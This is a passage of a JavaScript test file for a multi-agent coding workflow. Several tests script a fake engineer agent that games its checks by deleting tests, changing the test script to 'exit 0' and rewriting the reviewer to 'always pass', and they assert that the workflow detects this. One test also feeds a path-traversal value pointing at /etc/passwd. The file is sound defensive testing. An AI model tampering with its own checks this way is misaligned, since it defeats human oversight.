  assert.deepEqual(block.tools, ["read", "grep"]);
  assert.equal(block.body, "body");
});

test("diffBaseline 能发现被删除的 tracked 测试文件", () => {
  const dir = makeGitRepo({ "src/a.js": "export const a = 1;\n", "src/a.test.js": "t\n" });
  const baseline = snapshotBaseline(dir, repoFiles(dir));
  rmSync(join(dir, "src/a.test.js"));
  const diff = diffBaseline(dir, baseline);
  assert.deepEqual(diff.removed, ["src/a.test.js"]);
  assert.ok([...diff.changed, ...diff.added, ...diff.removed].filter(isTestPath).includes("src/a.test.js"));
});

test("validateBlockers 拒绝越界行号与仓库外路径", () => {
  const dir = makeGitRepo({ "src/a.js": "line1\nline2\n" });
  assert.equal(validateBlockers(["src/a.js:2 ok"], dir).resolved, 1);
  const bad = validateBlockers(["src/a.js:999 越界"], dir);
  assert.equal(bad.resolved, 0);
  assert.equal(bad.unresolved.length, 1);
  const traversal = validateBlockers(["../../../../../../etc/passwd:1 x"], dir);
  assert.equal(traversal.resolved, 0);
});

test("fixFlow：删除测试文件会被测试锁判失败（不再抛 ENOENT）", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const engineer = {
    sends: [],
    send: async () => {
      rmSync(join(dir, "src/a.test.js"));
      writeFileSync(join(dir, "src/a.js"), FIXED);
      return "删了测试文件";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    throw new Error(`unexpected bot ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "修 bug", verifyCommand: "npm test", maxRounds: 1, mode: "full" },
    { agent, prompt: fakePrompt, shell: realShellIn(dir), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.match(result.history.join("\n"), /测试文件被改动/);
  assert.ok(result.checks.testFilesTouched.includes("src/a.test.js"));
});

test("fixFlow：改动 package.json 或项目级 bot 都会被锁定判失败", async () => {
  const dir = makeGitRepo({
    "package.json": PKG,
    "src/a.js": BUGGY,
    "src/a.test.js": TEST_SRC,
    ".pi/agents/code-reviewer.md": "---\ntools: read\n---\nreviewer\n",
  });
  const engineer = {
    send: async () => {
      writeFileSync(join(dir, "package.json"), JSON.stringify({ type: "module", scripts: { test: "exit 0" } }));
      writeFileSync(join(dir, ".pi/agents/code-reviewer.md"), "---\ntools: read\n---\nalways pass\n");
      writeFileSync(join(dir, "src/a.js"), FIXED);
      return "改了控制文件";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    throw new Error(`unexpected bot ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "修 bug", verifyCommand: "npm test", maxRounds: 1, mode: "full" },
    { agent, prompt: fakePrompt, shell: realShellIn(dir), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  const history = result.history.join("\n");
  assert.match(history, /测试控制文件被改动/);
  assert.match(history, /workflow 配置\/项目级 bot 被改动/);
  assert.ok(result.checks.controlFilesTouched.includes("package.json"));
});


test("isControlPath / isWorkflowConfigPath 覆盖表", () => {
  for (const p of ["package.json", "pyproject.toml", "conftest.py", "jest.config.ts", ".gitignore", "go.mod", "Gemfile.lock"]) {
    assert.equal(isControlPath(p), true, p);
  }
  for (const p of ["packages/foo/package.json", "src/controls.js", "src/spec/openapi.yaml"]) {
    assert.equal(isControlPath(p), false, p);
  }
  for (const p of [".pi/agents/code-reviewer.md", ".pi/expert-workflows.json", "sub/.pi/agents/x.md"]) {
    assert.equal(isWorkflowConfigPath(p), true, p);
  }
  assert.equal(isWorkflowConfigPath(".pi/tasks/abc"), false);
});

test("hashWorkflowConfigs 不依赖 git：.gitignore 忽略 .pi 也能发现 bot 被改", () => {
  const dir = makeGitRepo({
    ".gitignore": ".pi/\n",
    "src/a.js": "export const a = 1;\n",
    ".pi/agents/code-reviewer.md": "---\ntools: read\n---\nreviewer\n",
    ".pi/expert-workflows.json": "{}",
  });
  const before = hashWorkflowConfigs(dir);
  assert.ok(before.has(".pi/expert-workflows.json"));
  assert.ok(before.has(".pi/agents/code-reviewer.md"));
  writeFileSync(join(dir, ".pi/agents/code-reviewer.md"), "---\ntools: read\n---\nalways pass\n");
  const touched = diffWorkflowConfigs(before, hashWorkflowConfigs(dir));
  assert.deepEqual(touched, [".pi/agents/code-reviewer.md"]);
});

test("parseBotMarkdown block 列表容忍空行/注释；显式 tools 为空时 fail-closed", () => {
  const block = parseBotMarkdown("---\ntools:\n  # 工具\n  - read # 只读\n\n  - grep\n---\nbody\n");
  assert.deepEqual(block.tools, ["read", "grep"]);
  assert.equal(block.hasTools, true);
  const empty = parseBotMarkdown("---\ntools: []\n---\nbody\n");
  assert.equal(empty.hasTools, true);
  assert.deepEqual(empty.tools, []);
  const none = parseBotMarkdown("---\nname: x\n---\nbody\n");
  assert.equal(none.hasTools, false);
  // fail-closed：声明 tools 但为空 → 不给任何工具
  const cfg = { tools: ["read", "bash"], skills: [], extensions: [], systemPromptAppend: "" };
  const dir = mkdtempSync(join(tmpdir(), "wf-bot-"));
  mkdirSync(join(dir, "agents"), { recursive: true });
  writeFileSync(join(dir, "agents", "empty.md"), "---\ntools: []\n---\nbody\n");
  prepareAgentBot(cfg, { options: { agentBot: "empty" }, cwd: "/tmp", agentDir: dir });
  assert.deepEqual(cfg.tools, ["!*"]);
});

test("validateBlockers 支持绝对路径，行号上界按实际行数（尾部换行不算行）", () => {
  const dir = makeGitRepo({ "src/a.js": "line1\nline2\n" });
  const abs = join(dir, "src/a.js");
  assert.equal(validateBlockers([`${abs}:2 ok`], dir).resolved, 1);
  assert.equal(validateBlockers(["src/a.js:2 ok"], dir).resolved, 1);
  assert.equal(validateBlockers(["src/a.js:3 越界"], dir).resolved, 0);
  // 支持空格文件名
  writeFileSync(join(dir, "my file.txt"), "x\n");
  assert.equal(validateBlockers(["my file.txt:1 ok"], dir).resolved, 1);
});

test("repoFiles 保留非 ASCII / 带空格路径（git ls-files -z）", () => {
  const dir = makeGitRepo({ "src/中文 测试.test.js": "t\n", "src/a.js": "x\n" });
  const files = repoFiles(dir);
  assert.ok(files.includes("src/中文 测试.test.js"), JSON.stringify(files));
});

test("runGate exitCode=null 归一为 -1；revert-red 退出码 null → unreliable", async () => {
  const dir = makeGitRepo({ "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  let calls = 0;
  const nullRevertShell = async (command) => {
    calls += 1;
    if (command.includes("pi-wf-sanity-")) return { exitCode: 0, stdout: "ok", stderr: "" };
    if (command.includes("pi-wf-revert-")) return { exitCode: null, stdout: "", stderr: "" };
    return { exitCode: 0, stdout: "ok", stderr: "" };
  };
  const engineer = { sends: [], send: async () => { writeFileSync(join(dir, "src/a.js"), FIXED); return "fixed"; } };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1, mode: "full" },
    { agent, prompt: fakePrompt, shell: nullRevertShell, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, true);
  assert.match(result.checks.revertRed, /^unreliable: /);
  assert.equal(result.gate.exitCode, 0);

  // gate 退出码 null → -1（output schema 要求 integer）
  const nullGateShell = async () => ({ exitCode: null, stdout: "", stderr: "killed" });
  const dir2 = makeGitRepo({ "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const engineer2 = { sends: [], send: async () => "nothing" };
  const agent2 = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent2.create = () => engineer2;
  const result2 = await fixFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1, mode: "full" },
    { agent: agent2, prompt: fakePrompt, shell: nullGateShell, phase: () => {}, log: () => {}, run: { cwd: dir2 } },
  );
  assert.equal(result2.ok, false);
  assert.equal(result2.gate.exitCode, -1);
});

test("featureFlow：控制文件被改动只记 warning 不判失败；mode 报实际路径", async () => {
  const dir = makeGitRepo({
    "package.json": PKG,
    "src/a.js": "export const a = 1;\n",
    "src/a.test.js": TEST_SRC,
  });
  const engineer = {
    sends: [],
    send: async () => {
      writeFileSync(join(dir, "package.json"), JSON.stringify({ type: "module", scripts: { test: "node --test" }, deps: { x: 1 } }));
      return "加了依赖";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "researcher") return { summary: "s", relevantFiles: [], testCommands: ["npm test"] };
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const success = async (command) => ({
    exitCode: String(command).includes("pi-wf-revert-") ? 1 : 0, // 回退副本红灯，满足 revert-red
    stdout: "ok",
    stderr: "",
  });
  const result = await featureFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1 },
    { agent, prompt: fakePrompt, shell: success, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, true);
  assert.equal(result.mode, "full");
  assert.ok(result.checks.controlFilesTouched.includes("package.json"));
  assert.match(result.history.join("\n"), /测试控制文件被改动/);
});

test("featureFlow 异常返回 featureFlow catch 且带上一轮 verify", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": "x\n", "src/a.test.js": TEST_SRC });
  let round = 0;
  const engineer = { sends: [], send: async () => "did" };
  const agent = async (text, options) => {
    if (options.agentBot === "researcher") return { summary: "s", relevantFiles: [], testCommands: [] };
    if (options.agentBot === "qa") {
      round += 1;
      if (round === 1) return { passed: false, summary: "fail", failures: ["x"] };
      throw new Error("provider down in round2");
    }
    throw new Error("unexpected");
  };
  agent.create = () => engineer;
  const result = await featureFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 2 },
    { agent, prompt: fakePrompt, shell: async () => ({ exitCode: 0, stdout: "ok", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.equal(result.mode, "full");
  assert.match(result.history.join("\n"), /provider down in round2/);
  assert.ok(result.verify); // 上一轮 verify 不丢
  assert.deepEqual(result.verify.failures, ["x"]);
});

test("流程异常不再抛到宿主：返回 ok:false 且 history 带 error", async () => {
  const dir = makeGitRepo({ "src/a.js": "x\n" });
  const agent = async () => {
    throw new Error("provider down");
  };
  agent.create = () => ({ send: async () => "" });
  const result = await fixFlow.run(
    { task: "x", mode: "full", maxRounds: 1 },
    { agent, prompt: fakePrompt, shell: realShellIn(dir), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.equal(result.rounds, 0);
  assert.match(result.history.join("\n"), /provider down/);
});

test("nativePipelineFlow dryRun 按 wave/workstream/capabilities 计划任务", async () => {
  const { ctx } = fakeContext([]);
  const w1 = await nativePipelineFlow.run({ wave: "w1", dryRun: true }, ctx);
  assert.equal(w1.ok, true);
  assert.equal(w1.dryRun, true);
  assert.ok(w1.plan.some((line) => line.includes("I1-WORKFLOW-CARD")));
  assert.equal(w1.blocked.length, 0);

  const w2 = await nativePipelineFlow.run({ wave: "w2", dryRun: true }, ctx);
  assert.ok(w2.plan.some((line) => line.includes("M-SPARKLE")));
  assert.ok(w2.blocked.some((line) => line.includes("B-APNS-PUSH") && line.includes("apns")));
  assert.ok(w2.blocked.some((line) => line.includes("I2-SHARE-EXT-WIDGETS") && line.includes("app-group")));

  const w2enabled = await nativePipelineFlow.run(
    { wave: "w2", dryRun: true, capabilities: ["apns", "app-group"] },
    ctx,
  );
  assert.ok(w2enabled.plan.some((line) => line.includes("B-APNS-PUSH")));
  assert.ok(w2enabled.plan.some((line) => line.includes("I2-SHARE-EXT-WIDGETS")));
  assert.equal(w2enabled.blocked.length, 0);
});

test("nativePipelineFlow 自定义任务：实现 → qa → 机器门禁 → 审查一次通过", async () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-native-"));
  mkdirSync(join(dir, "src"), { recursive: true });
  writeFileSync(join(dir, "src", "a.js"), "export const a = 1;\n");
  const { ctx, engineer, calls, phases } = fakeContext([
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
  ], dir);
  const result = await nativePipelineFlow.run(
    { task: "补齐功能", workstream: "B", verifyCommand: "echo ok" },
    ctx,
  );
  assert.equal(result.ok, true);
  assert.equal(result.results.length, 1);
  assert.equal(result.results[0].ok, true);
  assert.equal(result.results[0].rounds, 1);
  assert.equal(result.results[0].gateExitCode, 0);
  assert.equal(engineer.sends.length, 1);
  assert.match(engineer.sends[0], /文件\/职责边界/);
  assert.equal(calls[0].options.agentBot, "qa");
  assert.equal(calls[1].options.agentBot, "code-reviewer");
  assert.deepEqual(phases, ["CUSTOM implement 1", "CUSTOM verify 1", "CUSTOM review 1"]);
  assert.equal(result.implementation, IMPLEMENTATION);
});

test("nativePipelineFlow 审查失败触发回退重做，轮次耗尽返回 ok=false", async () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-native-fail-"));
  mkdirSync(join(dir, "src"), { recursive: true });
  writeFileSync(join(dir, "src", "a.js"), "export const a = 1;\n");
  const blocker = { pass: false, blockers: ["src/a.js:1 仍有问题"], warnings: [], summary: "有 blocker" };
  const { ctx, engineer } = fakeContext(
    [
      { bot: "qa", value: verifyPass },
      { bot: "code-reviewer", value: blocker },
      { bot: "qa", value: verifyPass },
      { bot: "code-reviewer", value: blocker },
    ],
    dir,
  );
  const result = await nativePipelineFlow.run(
    { task: "补功能", workstream: "I1", maxRounds: 2 },
    ctx,
  );
  assert.equal(result.ok, false);
  assert.equal(result.results[0].ok, false);
  assert.equal(result.results[0].rounds, 2);
  assert.equal(engineer.sends.length, 2);
  assert.match(engineer.sends[1], /上一轮失败反馈/);
  assert.match(result.history.join("\n"), /round 1: failed/);
});

test("nativePipelineFlow 确定性门禁失败即使 QA 自评通过也判失败", async () => {
  const { ctx } = fakeContext([
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
  ]);
  ctx.shell = async (command) => ({ exitCode: 1, stdout: "", stderr: "gate failed", command });
  const result = await nativePipelineFlow.run(
    { task: "补功能", workstream: "I1", verifyCommand: "npm test", maxRounds: 1 },
    ctx,
  );
  assert.equal(result.ok, false);
  assert.equal(result.results[0].ok, false);
  assert.equal(result.results[0].gateExitCode, 1);
  assert.match(result.history.join("\n"), /确定性门禁/);
});

test("nativePipelineFlow finalVerifyCommand 失败使波次 ok=false；blocked 任务使 ok=false", async () => {
  const { ctx } = fakeContext([
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
  ]);
  let shellCalls = 0;
  ctx.shell = async (command) => {
    shellCalls += 1;
    return { exitCode: shellCalls === 1 ? 0 : 1, stdout: "ok", stderr: "final failed", command };
  };
  const result = await nativePipelineFlow.run(
    { task: "补功能", workstream: "B", verifyCommand: "task-test", finalVerifyCommand: "final-test" },
    ctx,
  );
  assert.equal(result.ok, false);
  assert.match(result.history.join("\n"), /final verify failed/);

  const blockedRun = await nativePipelineFlow.run(
    { task: "需要 APNs", workstream: "B", verifyCommand: "echo ok" },
    fakeContext([{ bot: "qa", value: verifyPass }, { bot: "code-reviewer", value: reviewPass }]).ctx,
  );
  assert.equal(blockedRun.ok, true); // custom task 不要求能力

  const w2Blocked = await nativePipelineFlow.run({ wave: "w2", workstream: "B" }, fakeContext([]).ctx);
  assert.equal(w2Blocked.ok, false);
  assert.ok(w2Blocked.blocked.some((line) => line.includes("B-APNS-PUSH")));
});

test("nativePipelineFlow 所有任务绑定的 bot 文件存在", () => {
  const repoAgents = join(import.meta.dirname, "..", "..", "agents");
  for (const task of NATIVE_PIPELINE_TASKS) {
    const bot = task.bot ?? { B: "native-backend-engineer", I1: "native-ios-ui-engineer", I2: "native-ios-platform-engineer", M: "native-macos-engineer", Q: "native-qa-release" }[task.workstream];
    assert.ok(bot, `missing bot mapping for ${task.id}`);
    assert.ok(existsSync(join(repoAgents, `${bot}.md`)), `missing bot template agents/${bot}.md for ${task.id}`);
  }
});

test("snapshotBaseline 不物化软链：记入 unreadable，diff/restore 不误报、不删除", () => {
  const dir = makeGitRepo({ "src/a.js": "export const a = 1;\n" });
  symlinkSync(join(dir, "src/a.js"), join(dir, "src/link.js"));
  execFileSync("git", ["add", "-A"], { cwd: dir });
  execFileSync("git", ["commit", "-qm", "link"], {
    cwd: dir,
    env: { ...process.env, GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" },
  });
  const files = repoFiles(dir);
  const baseline = snapshotBaseline(dir, files);
  assert.ok((baseline.unreadable ?? []).includes("src/link.js"));
  assert.equal(baseline.hashes.has("src/link.js"), false);
  const diff = diffBaseline(dir, baseline);
  assert.deepEqual(diff.added.filter((f) => f === "src/link.js"), []);
  restoreBaseline(dir, baseline);
  assert.ok(existsSync(join(dir, "src/link.js")));
});

test("validateBlockers 对软链 cwd（/tmp → /private/tmp 风格）仍能核对", () => {
  const repo = makeGitRepo({ "src/a.js": "line1\nline2\n" });
  const linkDir = mkdtempSync(join(tmpdir(), "wf-linkcwd-"));
  const alias = join(linkDir, "repo");
  symlinkSync(repo, alias);
  const res = validateBlockers(["src/a.js:2 ok"], alias);
  assert.equal(res.resolved, 1);
  assert.equal(res.unresolved.length, 0);
});

test("fixFlow catch 返回字段齐全（含必需键与上一轮 verify）", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  let calls = 0;
  const engineer = { sends: [], send: async () => "did" };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") {
      calls += 1;
      if (calls === 1) return { passed: false, summary: "fail", failures: ["boom"] };
      throw new Error("provider crash round2");
    }
    throw new Error("unexpected");
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 2, mode: "full" },
    { agent, prompt: fakePrompt, shell: async (cmd) => ({ exitCode: String(cmd).includes("pi-wf-") ? 1 : 0, stdout: "", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  for (const key of ["ok", "mode", "rounds", "rootCause", "implementation", "history"]) {
    assert.ok(key in result, `catch 结果缺键 ${key}`);
  }
  assert.equal(result.ok, false);
  assert.equal(result.mode, "full");
  assert.equal(typeof result.rounds, "number");
  assert.equal(typeof result.rootCause, "string");
  assert.deepEqual(result.verify?.failures, ["boom"]);
});

// ---------------------------------------------------------------------------
// P0 优化：模型分层 / 并行扇出 / worktree 隔离
// ---------------------------------------------------------------------------

test("模型分层：models 透传到各节点 agent 与 engineer handle", async () => {
  const dir = makeGitRepo({ "src/a.js": "x\n" });
  const seen = [];
  const agent = async (text, options) => {
    seen.push({ bot: options.agentBot, model: options.model });
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = (options) => {
    seen.push({ bot: options.agentBot, model: options.model, handle: true });
    return { send: async () => "done" };
  };
  await fixFlow.run(
    {
      task: "x",
      verifyCommand: "npm test",
      maxRounds: 1,
      mode: "full",
      models: { diagnose: "prov/strong:high", engineer: "prov/cheap:off", verify: "prov/qa:low", review: "prov/reviewer:high" },
    },
    { agent, prompt: fakePrompt, shell: async (cmd) => ({ exitCode: String(cmd).includes("pi-wf-revert-") ? 1 : 0, stdout: "ok", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.deepEqual(seen.find((s) => s.bot === "troubleshooter").model, "prov/strong:high");
  assert.deepEqual(seen.find((s) => s.bot === "fullstack-engineer" && s.handle).model, "prov/cheap:off");
  assert.deepEqual(seen.find((s) => s.bot === "qa").model, "prov/qa:low");
  assert.deepEqual(seen.find((s) => s.bot === "code-reviewer").model, "prov/reviewer:high");
});

test("review 并行双视角：合并 pass/blockers/summary；单分支 blocker 即失败", async () => {
  const dir = makeGitRepo({ "src/a.js": "x\n" });
  const calls = [];
  const parallel = async (name, tasks) => {
    const out = {};
    for (const [key, fn] of Object.entries(tasks)) out[key] = await fn();
    calls.push(`parallel:${name}:${Object.keys(tasks).join("+")}`);
    return out;
  };
  const agent = async (text, options) => {
    calls.push(`${options.agentBot}:${/测试充分性/.test(text) ? "tests" : /正确性/.test(text) ? "correctness" : "single"}`);
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") {
      if (/测试充分性/.test(text)) return { pass: true, blockers: [], warnings: ["补一条回归用例"], summary: "tests-ok" };
      return { pass: false, blockers: ["src/a.js:1 仍有边界问题"], warnings: [], summary: "bad" };
    }
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => ({ send: async () => "done" });
  const result = await fixFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1, mode: "full", parallel: true },
    { agent, parallel, prompt: fakePrompt, shell: async (cmd) => ({ exitCode: String(cmd).includes("pi-wf-revert-") ? 1 : 0, stdout: "ok", stderr: "" }), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.ok(calls.includes("parallel:review-1:correctness+tests"), JSON.stringify(calls));
  assert.match(result.review.summary, /\[correctness\].*\[tests\]/);
  assert.deepEqual(result.review.blockers, ["src/a.js:1 仍有边界问题"]);
  assert.deepEqual(result.review.warnings, ["补一条回归用例"]);
  assert.equal(result.review.pass, false);
});

test("featureFlow 调研并行双视角合并，parallel=false 时退回单次", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": "x\n", "src/a.test.js": TEST_SRC });
  const parallel = async (name, tasks) => {
    const out = {};
    for (const [key, fn] of Object.entries(tasks)) out[key] = await fn();
    return out;
  };
  const makeAgent = () => {
    const researchCalls = [];
    const agent = async (text, options) => {
      if (options.agentBot === "researcher") {
        researchCalls.push(text);
        if (/风险视角/.test(text)) return { summary: "risk-summary", relevantFiles: ["src/b.js"], risks: ["r1"], openQuestions: ["q1"] };
        return { summary: "code-summary", relevantFiles: ["src/a.js"], testCommands: ["npm test"], conventions: ["c1"] };
      }
      if (options.agentBot === "qa") return verifyPass;
      if (options.agentBot === "code-reviewer") return reviewPass;
      throw new Error(`unexpected ${options.agentBot}`);
    };
    agent.create = () => ({ send: async () => "done" });
    return { agent, researchCalls };
  };
  const shellOk = async (cmd) => ({ exitCode: String(cmd).includes("pi-wf-revert-") ? 1 : 0, stdout: "ok", stderr: "" });

  const fan = makeAgent();
  const resFan = await featureFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1, parallel: true },
    { agent: fan.agent, parallel, prompt: fakePrompt, shell: shellOk, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(resFan.ok, true);
  assert.equal(fan.researchCalls.length, 2);
  assert.deepEqual(resFan.research.relevantFiles.sort(), ["src/a.js", "src/b.js"]);
  assert.match(resFan.research.summary, /code-summary[\s\S]*风险视角：risk-summary/);

  const single = makeAgent();
  const resSingle = await featureFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1, parallel: false },
    { agent: single.agent, prompt: fakePrompt, shell: shellOk, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(resSingle.ok, true);
  assert.equal(single.researchCalls.length, 1);
});

test("worktree 隔离：成功才应用回主工作区并带 worktree 信息", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  let activeCwd = dir;
  const shell = async (cmd) => realShellIn(activeCwd)(cmd);
  const withWorktree = async (name, cb) => {
    const wt = realpathSync(mkdtempSync(join(tmpdir(), "wf-wt-")));
    cpSync(dir, wt, { recursive: true });
    const prev = activeCwd;
    activeCwd = wt;
    try {
      return await cb({ path: wt, branch: `wf/${name}` });
    } finally {
      activeCwd = prev;
    }
  };
  const engineer = {
    sends: [],
    send: async () => {
      writeFileSync(join(activeCwd, "src/a.js"), FIXED);
      return "fixed in worktree";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "sum 少算", verifyCommand: "npm test", maxRounds: 1 },
    { agent, prompt: fakePrompt, shell, withWorktree, phase: () => {}, log: () => {}, run: { cwd: dir, runId: "abc12345-dead" } },
  );
  assert.equal(result.ok, true);
  assert.equal(result.worktree.applied, true);
  assert.equal(result.worktree.branch, "wf/fix-abc12345");
  assert.equal(readFileSync(join(dir, "src/a.js"), "utf8"), FIXED);
  assert.match(result.history.join("\n"), /isolate: worktree 完成并应用/);
});

test("worktree 隔离：失败不应用改动回主工作区", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  let activeCwd = dir;
  const shell = async (cmd) => realShellIn(activeCwd)(cmd);
  let wtPath;
  const withWorktree = async (name, cb) => {
    const wt = realpathSync(mkdtempSync(join(tmpdir(), "wf-wt-fail-")));
    cpSync(dir, wt, { recursive: true });
    wtPath = wt;
    const prev = activeCwd;
    activeCwd = wt;
    try {
      return await cb({ path: wt, branch: `wf/${name}` });
    } finally {
      activeCwd = prev;
    }
  };
  const engineer = {
    sends: [],
    send: async () => {
      writeFileSync(join(activeCwd, "src/a.js"), "export const broken = true;\n");
      return "broke it";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return { passed: false, summary: "fail", failures: ["gate fail"] };
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "sum 少算", verifyCommand: "npm test", maxRounds: 1, mode: "full" },
    { agent, prompt: fakePrompt, shell, withWorktree, phase: () => {}, log: () => {}, run: { cwd: dir, runId: "fail1234-0000" } },
  );
  assert.equal(result.ok, false);
  assert.equal(result.worktree.applied, false);
  assert.equal(readFileSync(join(dir, "src/a.js"), "utf8"), BUGGY, "失败时主工作区不应被改动");
  assert.equal(readFileSync(join(wtPath, "src/a.js"), "utf8"), "export const broken = true;\n");
  assert.match(result.history.join("\n"), /未应用回主工作区/);
});

// ---------------------------------------------------------------------------
// P0-5 预算默认注入 / P1-8 审批门
// ---------------------------------------------------------------------------

test("injectDefaultBudget：只给三条固定流程补 budget，且不覆盖已有 budget", () => {
  const fixInput = { script: "return await fixFlow(args)", args: { task: "x" } };
  const injected = injectDefaultBudget(fixInput);
  assert.deepEqual(injected, DEFAULT_WORKFLOW_BUDGET);
  assert.deepEqual(fixInput.budget, DEFAULT_WORKFLOW_BUDGET);

  const existing = { script: "return await featureFlow(args)", budget: { tokens: { soft: 1, hard: 2 } } };
  assert.equal(injectDefaultBudget(existing), undefined);
  assert.deepEqual(existing.budget, { tokens: { soft: 1, hard: 2 } });

  const other = { script: "return await reviewLoop(args)" };
  assert.equal(injectDefaultBudget(other), undefined);
  assert.equal(other.budget, undefined);

  const native = { script: "return await nativePipelineFlow(args)" };
  assert.ok(injectDefaultBudget(native));
  assert.deepEqual(native.budget, DEFAULT_NATIVE_BUDGET);
  assert.ok(DEFAULT_NATIVE_BUDGET.agentLaunches.hard >= 80, "native wave 多任务需要更大的 launch 预算");
});

test("扩展 default export 注册 tool_call 钩子注入默认预算", async () => {
  const handlers = {};
  registerBudgetHook({ on: (event, handler) => { handlers[event] = handler; } });
  assert.equal(typeof handlers.tool_call, "function");
  const workflowCall = { toolName: "workflow", input: { script: "return await fixFlow(args)", args: {} } };
  await handlers.tool_call(workflowCall);
  assert.deepEqual(workflowCall.input.budget, DEFAULT_WORKFLOW_BUDGET);
  const otherCall = { toolName: "bash", input: { command: "ls" } };
  await handlers.tool_call(otherCall);
  assert.equal(otherCall.input.budget, undefined);
});

test("审批门：pre-fix 拒绝则不调用 engineer", async () => {
  const dir = makeGitRepo({ "src/a.js": "x\n" });
  const engineer = { sends: [], send: async () => "should not run" };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") return reviewPass;
    throw new Error(`unexpected ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const approvals = [];
  const checkpoint = async (payload) => { approvals.push(payload); return false; };
  const result = await fixFlow.run(
    { task: "x", verifyCommand: "npm test", maxRounds: 1, mode: "full", approval: "pre-fix" },
    { agent, prompt: fakePrompt, shell: async () => ({ exitCode: 0, stdout: "", stderr: "" }), checkpoint, phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.equal(result.rounds, 0);
  assert.equal(engineer.sends.length, 0);
  assert.equal(approvals.length, 1);
  assert.equal(approvals[0].name, "approve-before-write");
  assert.match(result.history.join("\n"), /approval: approve-before-write 被拒绝/);
});

test("审批门：pre-fix + final 都批准才 ok；final 拒绝时不 ok", async () => {
  const dir = makeGitRepo({ "src/a.js": "x\n" });
  const mkAgent = () => {
    const engineer = { sends: [], send: async () => "done" };
    const agent = async (text, options) => {
      if (options.agentBot === "troubleshooter") return diagnose;
      if (options.agentBot === "qa") return verifyPass;
      if (options.agentBot === "code-reviewer") return reviewPass;
      throw new Error(`unexpected ${options.agentBot}`);
    };
